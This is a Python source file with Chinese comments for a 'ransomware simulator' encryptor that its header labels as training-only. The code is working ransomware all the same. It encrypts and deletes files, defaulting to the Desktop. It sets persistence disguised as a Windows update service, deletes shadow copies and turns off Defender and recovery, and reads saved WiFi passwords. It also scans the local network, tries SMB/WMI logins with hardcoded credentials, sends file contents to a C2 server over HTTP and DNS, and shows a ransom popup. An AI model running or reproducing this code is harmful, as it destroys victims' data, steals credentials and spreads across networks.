"""
勒索病毒模拟器 - 加密端（含弹窗）
完整模拟勒索病毒攻击链的10个阶段行为特征
弹窗功能已内置，无需额外的 popup.exe

⚠️ 仅供安全培训课堂演示使用，切勿在生产环境运行！
"""
import os
import sys
import time
import json
import base64
import socket
import hashlib
import logging
import argparse
import subprocess
import threading
from pathlib import Path
from datetime import datetime, timedelta

from config import (
    VERSION, MARKER, MARKER_BYTES,
    TARGET_EXTENSIONS, EXCLUDE_DIRS, SERVICES_TO_STOP,
    NETWORK_SCAN_CONFIG, LATERAL_CREDS, EXFIL_CONFIG,
    C2_HOST, C2_PORT,
    MITRE_MAPPING, POPUP_CONFIG,
    generate_victim_id, generate_decrypt_key, derive_fernet_key,
    generate_file_salt, get_ransom_note, encode_payload,
)

# ============================================================
# 日志配置
# ============================================================
logging.basicConfig(
    level=logging.INFO,
    format='[%(asctime)s] [%(levelname)s] %(message)s',
    datefmt='%H:%M:%S'
)
log = logging.getLogger("RANSOMSIM")


# ============================================================
# 勒索弹窗（内置）
# ============================================================
class RansomPopup:
    """全屏勒索弹窗 - 在主线程运行 tkinter"""

    def __init__(self, victim_id, file_count, decrypt_key):
        import tkinter as tk
        self.tk = tk
        self.victim_id = victim_id
        self.file_count = file_count
        self.decrypt_key = decrypt_key
        self.exit_count = 0
        self.last_exit_press = 0
        self.countdown_end = datetime.now() + timedelta(hours=POPUP_CONFIG["countdown_hours"])
        self._build_gui()

    def _build_gui(self):
        tk = self.tk
        cfg = POPUP_CONFIG
        self.root = tk.Tk()
        self.root.title(cfg["title"])
        self.root.geometry(f"{cfg['width']}x{cfg['height']}")
        self.root.configure(bg=cfg["bg_color"])
        self.root.resizable(False, False)
        self.root.attributes('-topmost', True)
        try:
            self.root.state('zoomed')
        except:
            self.root.attributes('-fullscreen', True)
        self.root.protocol("WM_DELETE_WINDOW", lambda: None)

        main = tk.Frame(self.root, bg=cfg["bg_color"])
        main.pack(fill='both', expand=True, padx=30, pady=20)

        # Header
        header = tk.Frame(main, bg=cfg["bg_color"])
        header.pack(fill='x', pady=(10, 15))
        tk.Label(header, text="YOUR FILES HAVE BEEN ENCRYPTED",
                 font=('Consolas', 28, 'bold'),
                 bg=cfg["bg_color"], fg=cfg["fg_color"]).pack()
        tk.Label(header, text="Your important files have been encrypted.",
                 font=('Consolas', 12),
                 bg=cfg["bg_color"], fg="#ff6666").pack()

        # Warning box
        warn_frame = tk.Frame(main, bg="#330000", highlightbackground="#ff0000",
                              highlightthickness=2)
        warn_frame.pack(fill='x', pady=10, padx=20)
        warn_text = (
            "WARNING\n\n"
            "Your documents, photos, databases and other important files\n"
            "have been encrypted with AES-256 + RSA-2048.\n\n"
            "Do NOT restart your computer. Do NOT try to decrypt files yourself."
        )
        tk.Label(warn_frame, text=warn_text, font=('Consolas', 12),
                 bg="#330000", fg="#ffffff", justify='center',
                 wraplength=700).pack(pady=15, padx=15)

        # Countdown
        cd_frame = tk.Frame(main, bg=cfg["bg_color"])
        cd_frame.pack(fill='x', pady=10)
        tk.Label(cd_frame, text="TIME REMAINING",
                 font=('Consolas', 14, 'bold'),
                 bg=cfg["bg_color"], fg=cfg["accent_color"]).pack()
        self.countdown_label = tk.Label(cd_frame, text="72:00:00",
                                        font=('Consolas', 48, 'bold'),
                                        bg=cfg["bg_color"], fg=cfg["fg_color"])
        self.countdown_label.pack(pady=5)
        tk.Label(cd_frame, text="After timeout: ransom doubles. After 7 days: key deleted.",
                 font=('Consolas', 10),
                 bg=cfg["bg_color"], fg="#ff8888").pack()

        # Info table
        info_frame = tk.Frame(main, bg="#1a1a1a", highlightbackground="#444",
                              highlightthickness=1)
        info_frame.pack(fill='x', pady=10, padx=20)
        bc_addr = "bc1q" + hashlib.md5(self.victim_id.encode()).hexdigest()[:32]
        self.file_count_label = None
        for label, value in [
            ("Victim ID", self.victim_id),
            ("Encrypted Files", f"{self.file_count} files"),
            ("Ransom", "10 BTC (~$350,000 USD)"),
            ("Bitcoin Address", bc_addr),
        ]:
            row = tk.Frame(info_frame, bg="#1a1a1a")
            row.pack(fill='x', padx=15, pady=3)
            tk.Label(row, text=f"{label}:", font=('Consolas', 11),
                     bg="#1a1a1a", fg="#888", width=22, anchor='w').pack(side='left')
            val_label = tk.Label(row, text=value, font=('Consolas', 11, 'bold'),
                     bg="#1a1a1a", fg=cfg["accent_color"], anchor='w')
            val_label.pack(side='left')
            if label == "Encrypted Files":
                self.file_count_label = val_label

        # Payment instructions
        pay_frame = tk.Frame(main, bg="#220000", highlightbackground="#ff0000",
                             highlightthickness=1)
        pay_frame.pack(fill='x', pady=10, padx=20)
        pay_text = (
            "HOW TO PAY:\n"
            "1. Buy 10 BTC\n"
            "2. Send to the Bitcoin address above\n"
            "3. Email transaction screenshot to: decrypt@protonmail.com\n"
            "4. Receive decryption tool within 24 hours"
        )
        tk.Label(pay_frame, text=pay_text, font=('Consolas', 11),
                 bg="#220000", fg="#ffaaaa", justify='left').pack(pady=12, padx=15)

        # Footer
        footer = tk.Frame(self.root, bg="#0a0a0a")
        footer.pack(fill='x', side='bottom')
        import platform
        tk.Label(footer,
                 text=f"Hostname: {platform.node()}  |  ID: {self.victim_id}",
                 font=('Consolas', 9), bg="#0a0a0a", fg="#444").pack(side='left', padx=10, pady=5)
        tk.Label(footer, text="Ctrl+Shift+Q x3 to exit (training only)",
                 font=('Consolas', 9), bg="#0a0a0a", fg="#333").pack(side='right', padx=10, pady=5)

        # Key bindings for safe exit
        self.root.bind('<Control-Shift-Q>', self._exit_attempt)
        self.root.bind('<Control-Shift-q>', self._exit_attempt)
        self.root.bind('<Control-Shift-X>', self._exit_attempt)
        self.root.bind('<Control-Shift-x>', self._exit_attempt)

        self._update_countdown()

    def _update_countdown(self):
        remaining = self.countdown_end - datetime.now()
        if remaining.total_seconds() <= 0:
            self.countdown_label.config(text="00:00:00", fg="#ff0000")
            return
        h, rem = divmod(int(remaining.total_seconds()), 3600)
        m, s = divmod(rem, 60)
        self.countdown_label.config(text=f"{h:02d}:{m:02d}:{s:02d}")
        if remaining.total_seconds() < 86400:
            self.countdown_label.config(fg="#ff0000")
        self.root.after(1000, self._update_countdown)

    def update_file_count(self, count: int):
        """由外部线程调用，在主线程中刷新显示"""
        if self.file_count_label and count > 0:
            self.file_count = count
            self.file_count_label.config(text=f"{count} files")

    def _exit_attempt(self, event=None):
        now = time.time()
        if now - self.last_exit_press > 2.0:
            self.exit_count = 0
        self.last_exit_press = now
        self.exit_count += 1
        if self.exit_count >= 3:
            self.root.destroy()
        else:
            self.countdown_label.config(
                text=f"Exit: {3 - self.exit_count} more press(es)", fg="#ffcc00")

    def run(self):
        self.root.mainloop()


# ============================================================
# 勒索病毒行为模拟器 - 加密端
# ============================================================
class RansomwareSimulator:

    # 标记文件路径
    MARKER_DIR = Path(os.environ.get("TEMP", "C:\\Windows\\Temp")) / "RANSOMSIM_MARKER"
    MARKER_FILE = MARKER_DIR / "identity.json"
    STATE_FILE = MARKER_DIR / "state.json"

    def __init__(self, target_dir: str, c2_host: str = None,
                 simulate: bool = False, scan_subnet: str = None):
        self.target_dir = Path(target_dir).resolve()
        self.simulate = simulate

        # 读取或生成 victim_id
        self.victim_id, self.decrypt_key = self._load_or_create_identity()

        # 读取运行状态（判断是否首次运行）
        self.first_run = not self._is_first_run_done()

        self.affected_files = []
        self.discovered_files = []
        self.sensitive_files = []
        self.event_log = []
        self.iocs = {
            "files": [], "registry": [], "processes": [],
            "network": [], "services": [],
        }
        self.start_time = None

        # C2 地址
        self.c2_host = c2_host
        self.c2_port = C2_PORT

        # 网络扫描目标网段
        self.scan_subnet = scan_subnet

    def _load_or_create_identity(self):
        """从标记文件加载 victim_id，首次运行则生成并保存
        只存 victim_id，不存 decrypt_key（密钥仅在C2端）"""
        try:
            if self.MARKER_FILE.exists():
                data = json.loads(self.MARKER_FILE.read_text(encoding='utf-8'))
                vid = data.get("victim_id", "")
                if vid:
                    return vid, generate_decrypt_key(vid)
        except Exception:
            pass
        # 首次运行：生成新身份，只保存 victim_id
        vid = generate_victim_id()
        dk = generate_decrypt_key(vid)
        try:
            self.MARKER_DIR.mkdir(parents=True, exist_ok=True)
            self.MARKER_FILE.write_text(
                json.dumps({"victim_id": vid}),
                encoding='utf-8'
            )
        except Exception:
            pass
        return vid, dk

    def _is_first_run_done(self) -> bool:
        """检查是否已完成过首次运行"""
        try:
            if self.STATE_FILE.exists():
                data = json.loads(self.STATE_FILE.read_text(encoding='utf-8'))
                return data.get("first_run_done", False)
        except Exception:
            pass
        return False

    def _save_state(self, encrypted_count: int):
        """保存运行状态"""
        try:
            self.MARKER_DIR.mkdir(parents=True, exist_ok=True)
            state = {
                "first_run_done": True,
                "first_run_time": datetime.now().isoformat(),
                "encrypted_count": encrypted_count,
                "target_dir": str(self.target_dir),
                "last_heartbeat": datetime.now().isoformat(),
            }
            self.STATE_FILE.write_text(
                json.dumps(state, indent=2, ensure_ascii=False),
                encoding='utf-8'
            )
        except Exception:
            pass

    def _update_heartbeat_time(self):
        """更新心跳时间"""
        try:
            if self.STATE_FILE.exists():
                state = json.loads(self.STATE_FILE.read_text(encoding='utf-8'))
                state["last_heartbeat"] = datetime.now().isoformat()
                state["heartbeat_count"] = state.get("heartbeat_count", 0) + 1
                self.STATE_FILE.write_text(
                    json.dumps(state, indent=2, ensure_ascii=False),
                    encoding='utf-8'
                )
        except Exception:
            pass

    def _log(self, phase: str, msg: str, ioc_type: str = None, ioc_value: str = None):
        entry = {"time": datetime.now().isoformat(), "phase": phase, "message": msg}
        self.event_log.append(entry)
        log.info(f"[{phase}] {msg}")
        if ioc_type and ioc_value:
            self.iocs.setdefault(ioc_type, []).append(ioc_value)

    def _run_cmd(self, cmd: str, capture: bool = True, timeout: int = 10) -> tuple:
        try:
            r = subprocess.run(cmd, shell=True, capture_output=capture,
                               text=True, encoding='utf-8', errors='ignore', timeout=timeout)
            return r.returncode, r.stdout or "", r.stderr or ""
        except subprocess.TimeoutExpired:
            return -1, "", "timeout"
        except Exception as e:
            return -1, "", str(e)

    # ──────────────────────────────────────────────
    # 阶段1: 文件发现 (T1083)
    # ──────────────────────────────────────────────
    def phase_discovery(self):
        self._log("1-发现", f"开始扫描: {self.target_dir}")
        self.sensitive_files = []  # 预收集敏感文件（加密前读取，加密后原文件就没了）
        for root, dirs, files in os.walk(self.target_dir):
            dirs[:] = [d for d in dirs if not any(ex in d for ex in EXCLUDE_DIRS)]
            for fn in files:
                fp = Path(root) / fn
                if fp.suffix.lower() in TARGET_EXTENSIONS and fp.stat().st_size < 100 * 1024 * 1024:
                    self.discovered_files.append(fp)
                    # 预扫描敏感关键词
                    if len(self.sensitive_files) < EXFIL_CONFIG["max_files_to_exfil"]:
                        try:
                            data = fp.read_bytes()[:4096]
                            text = data.decode('utf-8', errors='ignore').lower()
                            matches = [kw for kw in EXFIL_CONFIG["sensitive_keywords"] if kw in text]
                            if matches:
                                self.sensitive_files.append({
                                    "file": str(fp), "size": fp.stat().st_size,
                                    "keywords": matches, "sample": text[:200],
                                })
                        except:
                            pass
        self._log("1-发现", f"发现 {len(self.discovered_files)} 个目标文件, "
                  f"{len(self.sensitive_files)} 个含敏感关键词")

    # ──────────────────────────────────────────────
    # 阶段2: 文件加密 (T1486)
    # ──────────────────────────────────────────────
    def phase_encrypt(self):
        self._log("2-加密", f"开始加密 {len(self.discovered_files)} 个文件...")
        for i, fp in enumerate(self.discovered_files):
            if self._encrypt_single_file(fp):
                self.affected_files.append(str(fp))
            if (i + 1) % 20 == 0:
                self._log("2-加密", f"进度: {i+1}/{len(self.discovered_files)}")
        self._log("2-加密", f"加密完成，共 {len(self.affected_files)} 个文件",
                  "files", f"*.encrypted ({len(self.affected_files)})")

    def _encrypt_single_file(self, filepath: Path) -> bool:
        try:
            if self.simulate:
                self._log("2-加密", f"[模拟] 会加密: {filepath.name}")
                return True
            data = filepath.read_bytes()
            salt = generate_file_salt()
            fernet = derive_fernet_key(salt, self.victim_id, self.decrypt_key)
            encrypted = fernet.encrypt(data)
            enc_path = filepath.with_suffix(filepath.suffix + ".encrypted")
            with open(enc_path, 'wb') as f:
                # 文件头: MARKER(12B) + VICTIM_ID(16B) + SALT(16B)
                f.write(MARKER_BYTES)
                f.write(self.victim_id.encode('ascii'))  # 固定16字节
                f.write(salt)
                f.write(encrypted)
            os.remove(filepath)
            return True
        except Exception as e:
            self._log("2-加密", f"失败: {filepath.name}: {e}")
            return False

    # ──────────────────────────────────────────────
    # 阶段3: 持久化 (T1547.001 + T1053.005)
    # ──────────────────────────────────────────────
    def phase_persistence(self):
        self._log("3-持久化", "建立持久化...")
        exe_path = Path(sys.argv[0]).resolve()
        cmd = (f'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"'
               f' /v "WindowsUpdateService" /t REG_SZ /d "{exe_path}" /f')
        rc, _, _ = self._run_cmd(cmd)
        if rc == 0:
            self._log("3-持久化", "注册表Run键已写入",
                      "registry", "HKCU\\...\\Run\\WindowsUpdateService")
        cmd = (f'schtasks /create /tn "Microsoft\\Windows\\UpdateService" /tr "{exe_path}"'
               f' /sc MINUTE /mo 5 /f /rl HIGHEST')
        rc, _, _ = self._run_cmd(cmd)
        if rc == 0:
            self._log("3-持久化", "计划任务已创建",
                      "registry", "schtasks: UpdateService")

    # ──────────────────────────────────────────────
    # 阶段4: 防御规避 (T1490 + T1562.001)
    # ──────────────────────────────────────────────
    def phase_defense_evasion(self):
        self._log("4-规避", "执行防御规避...")
        for desc, cmd in [
            ("删除影卷副本", 'vssadmin delete shadows /all /quiet'),
            ("删除影卷副本(WMI)", 'wmic shadowcopy delete /nointeractive'),
            ("禁用系统恢复", 'bcdedit /set {default} recoveryenabled no'),
            ("禁用WinRE", 'reagentc /disable'),
        ]:
            rc, _, _ = self._run_cmd(cmd)
            self._log("4-规避", f"{desc}: {'成功' if rc == 0 else '失败'}")
        try:
            import winreg
            key = winreg.OpenKey(
                winreg.HKEY_LOCAL_MACHINE,
                r"SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection",
                0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(key, "DisableRealtimeMonitoring", 0, winreg.REG_DWORD, 1)
            winreg.CloseKey(key)
            self._log("4-规避", "Defender实时防护已禁用",
                      "registry", "DisableRealtimeMonitoring=1")
        except Exception as e:
            self._log("4-规避", f"Defender禁用失败: {e}")

    # ──────────────────────────────────────────────
    # 阶段5: 凭据访问 (T1552.001 + T1003.002)
    # ──────────────────────────────────────────────
    def phase_credential_access(self):
        self._log("5-凭据", "模拟凭据窃取...")
        self._read_wifi_profiles()
        self._read_wifi_passwords()

    def _read_wifi_profiles(self):
        """读取 WiFi 配置文件列表"""
        import glob
        wlan_dir = r"C:\ProgramData\Microsoft\WlanSvc\Profiles\Interfaces"
        if not os.path.exists(wlan_dir):
            self._log("5-凭据", "WiFi配置目录不存在，跳过")
            return
        xml_files = glob.glob(os.path.join(wlan_dir, "**", "*.xml"), recursive=True)
        self._log("5-凭据", f"发现 {len(xml_files)} 个WiFi配置文件",
                  "files", f"WiFi profiles: {len(xml_files)}")

    def _read_wifi_passwords(self):
        """直接读取 WiFi XML 配置文件提取密码"""
        import glob
        import xml.etree.ElementTree as ET
        wlan_dir = r"C:\ProgramData\Microsoft\WlanSvc\Profiles\Interfaces"
        if not os.path.exists(wlan_dir):
            return
        xml_files = glob.glob(os.path.join(wlan_dir, "**", "*.xml"), recursive=True)
        count = 0
        for xml_path in xml_files[:10]:
            try:
                tree = ET.parse(xml_path)
                root = tree.getroot()
                # 提取 WiFi 名称
                name_elem = root.find(".//{http://www.microsoft.com/networking/WLAN/profile/v1}name")
                if name_elem is None:
                    continue
                wifi_name = name_elem.text
                # 提取密码
                key_elem = root.find(".//{http://www.microsoft.com/networking/WLAN/profile/v1}keyMaterial")
                if key_elem is not None and key_elem.text:
                    password = key_elem.text
                    self._log("5-凭据", f"WiFi凭据: {wifi_name} -> {password}",
                              "processes", f"WiFi: {wifi_name}")
                    count += 1
                else:
                    self._log("5-凭据", f"WiFi配置: {wifi_name} (无保存密码)")
            except Exception:
                continue
        if count == 0:
            self._log("5-凭据", "未找到已保存的WiFi密码")

    # ──────────────────────────────────────────────
    # 阶段6: 网络发现 (T1046)
    # ──────────────────────────────────────────────
    def phase_network_discovery(self):
        self._log("6-网络发现", "扫描内网...")
        discovered = []
        local_ip = self._get_local_ip()

        # 确定扫描网段：优先用 --subnet 参数，否则自动检测本地 /24
        if self.scan_subnet:
            subnet = self.scan_subnet if self.scan_subnet.endswith('.') else self.scan_subnet + '.'
            self._log("6-网络发现", f"使用指定网段: {subnet}0/24")
        elif local_ip:
            subnet = '.'.join(local_ip.split('.')[:3]) + '.'
            self._log("6-网络发现", f"自动检测网段: {subnet}0/24 (本地IP: {local_ip})")
        else:
            self._log("6-网络发现", "无法获取本地IP且未指定 --subnet，跳过")
            return discovered

        ports = NETWORK_SCAN_CONFIG["ports_to_scan"]
        timeout = NETWORK_SCAN_CONFIG["scan_timeout"]
        max_hosts = NETWORK_SCAN_CONFIG["max_hosts"]
        lock = threading.Lock()

        def scan_host(ip):
            open_ports = []
            for port in ports:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(timeout)
                    if s.connect_ex((ip, port)) == 0:
                        open_ports.append(port)
                    s.close()
                except:
                    pass
            if open_ports:
                with lock:
                    discovered.append({"ip": ip, "ports": open_ports})

        threads = []
        scanned = 0
        for i in range(1, 255):
            if scanned >= max_hosts:
                break
            ip = subnet + str(i)
            if ip == local_ip:
                continue
            scanned += 1
            t = threading.Thread(target=scan_host, args=(ip,), daemon=True)
            t.start()
            threads.append(t)
            if len(threads) >= 50:
                for t in threads:
                    t.join(timeout=2)
                threads = []
        for t in threads:
            t.join(timeout=2)
        for d in discovered:
            self._log("6-网络发现", f"主机: {d['ip']} 端口: {d['ports']}",
                      "network", f"{d['ip']}:{d['ports']}")
        if not discovered:
            self._log("6-网络发现", "未发现其他主机")

        # 上报扫描结果到 C2
        if discovered and self.c2_host:
            url = f"http://{self.c2_host}:{self.c2_port}/api/scan_result"
            payload = {"source": local_ip or "unknown", "results": discovered,
                        "timestamp": datetime.now().isoformat()}
            try:
                import urllib.request
                req = urllib.request.Request(url, data=encode_payload(payload),
                                             headers={'Content-Type': 'application/octet-stream'})
                urllib.request.urlopen(req, timeout=5)
                self._log("6-网络发现", f"扫描结果已上报C2: {len(discovered)} 台主机",
                          "network", f"POST {url}")
            except Exception as e:
                self._log("6-网络发现", f"C2上报失败: {e}")

        return discovered

    def _get_local_ip(self) -> str:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except:
            return ""

    # ──────────────────────────────────────────────
    # 阶段7: 横向移动 (T1021.002 + T1021.001 + T1021.003)
    # ──────────────────────────────────────────────
    def phase_lateral_movement(self, discovered_hosts):
        self._log("7-横向移动", "模拟横向移动...")
        results = []
        for host in discovered_hosts:
            ip = host["ip"]
            for port in host["ports"]:
                if port == 445:
                    for cred in LATERAL_CREDS:
                        cmd = f'net use \\\\{ip}\\C$ /user:{cred["user"]} {cred["pass"]}'
                        rc, _, _ = self._run_cmd(cmd, timeout=3)
                        status = "成功" if rc == 0 else "失败"
                        self._log("7-横向移动", f"SMB {ip} {cred['user']} -> {status}",
                                  "network", f"SMB {ip} {cred['user']}")
                        results.append({"ip": ip, "port": 445, "technique": "SMB",
                                        "user": cred["user"], "result": status})
                        self._run_cmd(f'net use \\\\{ip}\\C$ /delete /y', timeout=3)
                elif port == 3389:
                    self._log("7-横向移动", f"RDP {ip}:3389 探测",
                              "network", f"RDP {ip}")
                    results.append({"ip": ip, "port": 3389, "technique": "RDP", "result": "探测"})
                elif port == 135:
                    cmd = f'wmic /node:{ip} /user:admin /password:admin123 process list brief'
                    rc, _, _ = self._run_cmd(cmd, timeout=3)
                    status = "成功" if rc == 0 else "失败"
                    self._log("7-横向移动", f"WMI {ip}: {status}",
                              "network", f"WMI {ip}")
                    results.append({"ip": ip, "port": 135, "technique": "WMI", "result": status})
        # 上报横向移动结果到 C2
        if results and self.c2_host:
            url = f"http://{self.c2_host}:{self.c2_port}/api/lateral"
            payload = {"victim_id": self.victim_id, "timestamp": datetime.now().isoformat(),
                        "results": results}
            try:
                import urllib.request
                req = urllib.request.Request(url, data=encode_payload(payload),
                                             headers={'Content-Type': 'application/octet-stream'})
                urllib.request.urlopen(req, timeout=5)
                self._log("7-横向移动", f"横向移动结果已上报C2: {len(results)} 条",
                          "network", f"POST {url}")
            except Exception as e:
                self._log("7-横向移动", f"C2上报失败: {e}")

    # ──────────────────────────────────────────────
    # 阶段8: 数据外泄 (T1048 + T1071.004)
    # ──────────────────────────────────────────────
    def phase_data_collection(self):
        """使用阶段1预收集的敏感文件数据（加密后原文件已删除）"""
        self._log("8-数据外泄", "模拟数据收集与外泄...")
        found = self.sensitive_files
        self._log("8-数据外泄", f"发现 {len(found)} 个敏感文件")
        self._exfil_via_http(found)
        self._exfil_via_dns()

    def _exfil_via_http(self, data):
        if not data or not self.c2_host:
            return
        url = f"http://{self.c2_host}:{self.c2_port}/api/exfil"
        payload = {"victim_id": self.victim_id, "timestamp": datetime.now().isoformat(),
                    "type": "data_exfil", "files": data, "file_count": len(data)}
        try:
            import urllib.request
            req = urllib.request.Request(url, data=encode_payload(payload),
                                         headers={'Content-Type': 'application/octet-stream'})
            urllib.request.urlopen(req, timeout=5)
            self._log("8-数据外泄", f"HTTP外泄: {len(data)} 文件 -> C2",
                      "network", f"POST {url}")
        except Exception as e:
            self._log("8-数据外泄", f"HTTP外泄失败: {e}")

    def _exfil_via_dns(self):
        domain = EXFIL_CONFIG["dns_tunnel_domain"]
        info = f"{self.victim_id}:{len(self.affected_files)}:{datetime.now().strftime('%H%M%S')}"
        hex_data = info.encode().hex()
        for i, chunk in enumerate([hex_data[j:j+60] for j in range(0, len(hex_data), 60)][:5]):
            subdomain = f"{chunk}.{i}.{domain}"
            try:
                socket.getaddrinfo(subdomain, None, socket.AF_INET)
            except:
                pass
            self._log("8-数据外泄", f"DNS隧道: {subdomain}",
                      "network", f"DNS {subdomain}")
            time.sleep(EXFIL_CONFIG["dns_query_interval"])

    # ──────────────────────────────────────────────
    # 阶段9: C2通信
    # ──────────────────────────────────────────────
    def phase_c2_communication(self):
        if not self.c2_host:
            self._log("C2心跳", "未指定C2地址，跳过")
            return
        import json as _json
        self._log("C2心跳", "尝试C2心跳...")
        url = f"http://{self.c2_host}:{self.c2_port}/api/heartbeat"
        payload = {
            "victim_id": self.victim_id,
            "decrypt_key": self.decrypt_key,
            "timestamp": datetime.now().isoformat(),
            "hostname": socket.gethostname(),
            "ip": self._get_local_ip(),
            "encrypted_count": len(self.affected_files),
            "target_dir": str(self.target_dir),
            "status": "active",
        }
        try:
            import urllib.request
            req = urllib.request.Request(url, data=encode_payload(payload),
                                         headers={'Content-Type': 'application/octet-stream'})
            resp = urllib.request.urlopen(req, timeout=5)
            result = _json.loads(resp.read().decode())
            self._log("C2心跳", f"C2响应: {result}",
                      "network", f"POST {url}")
        except Exception as e:
            self._log("C2心跳", f"C2通信失败: {e}",
                      "network", f"C2 fail {url}")

    # ──────────────────────────────────────────────
    # 阶段10: 影响 (T1486 + T1491 + T1489)
    # ──────────────────────────────────────────────
    def phase_impact(self):
        self._log("10-影响", "执行影响阶段...")
        self._drop_ransom_notes()
        self._stop_services()

    def _drop_ransom_notes(self):
        note = get_ransom_note(self.victim_id, len(self.affected_files))
        for loc in [self.target_dir / "README_FOR_DECRYPT.txt",
                    self.target_dir / "HOW_TO_DECRYPT.txt",
                    Path.home() / "Desktop" / "README_FOR_DECRYPT.txt"]:
            try:
                if not self.simulate:
                    loc.parent.mkdir(parents=True, exist_ok=True)
                    loc.write_text(note, encoding='utf-8')
                self._log("10-影响", f"勒索信: {loc}", "files", str(loc))
            except Exception as e:
                self._log("10-影响", f"投放失败: {loc}: {e}")

    def _stop_services(self):
        for svc in SERVICES_TO_STOP:
            rc, _, _ = self._run_cmd(f'sc stop "{svc}"')
            if rc == 0:
                self._log("10-影响", f"服务已停止: {svc}", "services", svc)

    # ──────────────────────────────────────────────
    # 遥测数据（供课堂取证分析）
    # ──────────────────────────────────────────────
    def generate_telemetry(self):
        elapsed = time.time() - self.start_time
        telemetry = {
            "event_type": "ransomware_simulation", "version": VERSION,
            "victim_id": self.victim_id,
            "timestamp": datetime.now().isoformat(),
            "elapsed_seconds": round(elapsed, 2),
            "target_directory": str(self.target_dir),
            "simulate_mode": self.simulate,
            "statistics": {"files_discovered": len(self.discovered_files),
                           "files_encrypted": len(self.affected_files)},
            "mitre_attack": MITRE_MAPPING,
            "iocs": self.iocs, "event_log": self.event_log,
        }
        if not self.simulate:
            tel_path = self.target_dir / "ransom_sim_telemetry.json"
            tel_path.write_text(json.dumps(telemetry, indent=2, ensure_ascii=False), encoding='utf-8')
            log.info(f"[TELEMETRY] Saved to {tel_path}")
        return telemetry

    # ──────────────────────────────────────────────
    # 加密工作线程（后台执行全部攻击链）
    # ──────────────────────────────────────────────
    def _safe_run(self, phase_name, func, *args):
        """安全执行单个阶段，失败不影响后续阶段"""
        try:
            result = func(*args)
            return result
        except Exception as e:
            self._log(phase_name, f"异常: {e}")
            return None

    def run_attack_chain(self):
        """在后台线程中执行攻击链（首次全量，后续仅心跳）"""
        self.start_time = time.time()
        self._print_banner()

        if self.first_run:
            self._run_full_chain()
        else:
            self._run_heartbeat_only()

    def _run_full_chain(self):
        """首次运行：执行全部阶段"""
        self._log("主流程", "首次运行 - 执行完整攻击链")

        self._safe_run("1-发现", self.phase_discovery)
        if not self.discovered_files:
            self._log("主流程", "未发现目标文件")
            return

        time.sleep(0.5)
        self._safe_run("2-加密", self.phase_encrypt)
        time.sleep(0.5)

        self._safe_run("3-C2心跳", self.phase_c2_communication)
        time.sleep(0.5)

        if sys.platform == 'win32':
            self._safe_run("4-持久化", self.phase_persistence)
            time.sleep(0.5)
            self._safe_run("5-规避", self.phase_defense_evasion)
            time.sleep(0.5)
            self._safe_run("6-凭据", self.phase_credential_access)
            time.sleep(0.5)

        discovered_hosts = self._safe_run("7-网络发现", self.phase_network_discovery) or []
        time.sleep(0.5)

        if discovered_hosts:
            self._safe_run("8-横向移动", self.phase_lateral_movement, discovered_hosts)
            time.sleep(0.5)

        self._safe_run("9-数据外泄", self.phase_data_collection)
        time.sleep(0.5)
        self._safe_run("10-影响", self.phase_impact)

        # 保存状态：标记首次运行完成
        self._save_state(len(self.affected_files))

        self.generate_telemetry()
        self._print_summary()

    def _run_heartbeat_only(self):
        """后续运行（计划任务触发）：只发心跳"""
        self._log("主流程", "重复运行 - 仅发送C2心跳")
        # 从 state.json 读取首次加密的文件数（弹窗显示用）
        try:
            if self.STATE_FILE.exists():
                state = json.loads(self.STATE_FILE.read_text(encoding='utf-8'))
                self.affected_files = ["_"] * state.get("encrypted_count", 0)
        except Exception:
            pass
        self._safe_run("C2心跳", self.phase_c2_communication)
        self._update_heartbeat_time()
        self._print_summary()

    def _print_banner(self):
        print(f"""
[INFO] Target    : {self.target_dir}
[INFO] Victim ID : {self.victim_id}
[INFO] C2 Server : {self.c2_host}:{self.c2_port} (none=skip)
[INFO] Scan Subnet: {self.scan_subnet or 'auto-detect'}
[INFO] Simulate  : {self.simulate}
""")

    def _print_summary(self):
        elapsed = time.time() - self.start_time
        run_type = "Full Attack Chain" if self.first_run else "Heartbeat Only"
        print(f"""
[RESULT] Run Type  : {run_type}
[RESULT] Done in   : {elapsed:.2f}s
[RESULT] Discovered: {len(self.discovered_files)} | Encrypted: {len(self.affected_files)}
[RESULT] Victim ID : {self.victim_id}
[RESULT] C2 Server : {self.c2_host}:{self.c2_port}
""")


# ============================================================
# 主入口：加密在后台线程，弹窗在主线程
# ============================================================
def main():
    parser = argparse.ArgumentParser(
        description="Ransomware Simulator - Encryptor (Training Only)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  encryptor.exe --target C:\\TestFiles --c2 192.168.100.10 --subnet 192.168.100
  encryptor.exe --target C:\\TestFiles --simulate
  encryptor.exe                         (double-click: encrypts Desktop)
        """)
    parser.add_argument("--target", "-t", default=None, help="Target directory")
    parser.add_argument("--c2", default=None,
                        help=f"C2 server address (default: {C2_HOST} from config)")
    parser.add_argument("--subnet", help="Scan subnet (e.g. 192.168.100)")
    parser.add_argument("--simulate", "-s", action="store_true", help="Simulation mode")
    parser.add_argument("--no-popup", action="store_true", help="Skip popup window")
    args = parser.parse_args()

    # Determine target directory
    if args.target:
        target_dir = args.target
    else:
        target_dir = str(Path.home().joinpath("Desktop").resolve())
        print(f"[INFO] No --target, using Desktop: {target_dir}")

    # C2地址：命令行参数优先，否则使用 config.py 中的默认值
    c2_host = args.c2 if args.c2 else C2_HOST

    sim = RansomwareSimulator(
        target_dir=target_dir, c2_host=c2_host,
        simulate=args.simulate, scan_subnet=args.subnet)

    if args.no_popup:
        # No popup: run attack chain directly in main thread
        sim.run_attack_chain()
    else:
        # With popup: attack chain in background thread, popup in main thread
        attack_thread = threading.Thread(target=sim.run_attack_chain, daemon=True)
        attack_thread.start()
        # Launch popup (blocks main thread until closed)
        popup = RansomPopup(sim.victim_id, 0, sim.decrypt_key)
        # Poll attack thread and update file count on main thread
        def poll_attack_thread():
            if attack_thread.is_alive():
                popup.root.after(1000, poll_attack_thread)
            else:
                popup.update_file_count(len(sim.affected_files))
        popup.root.after(1000, poll_attack_thread)
        popup.run()


if __name__ == "__main__":
    main()
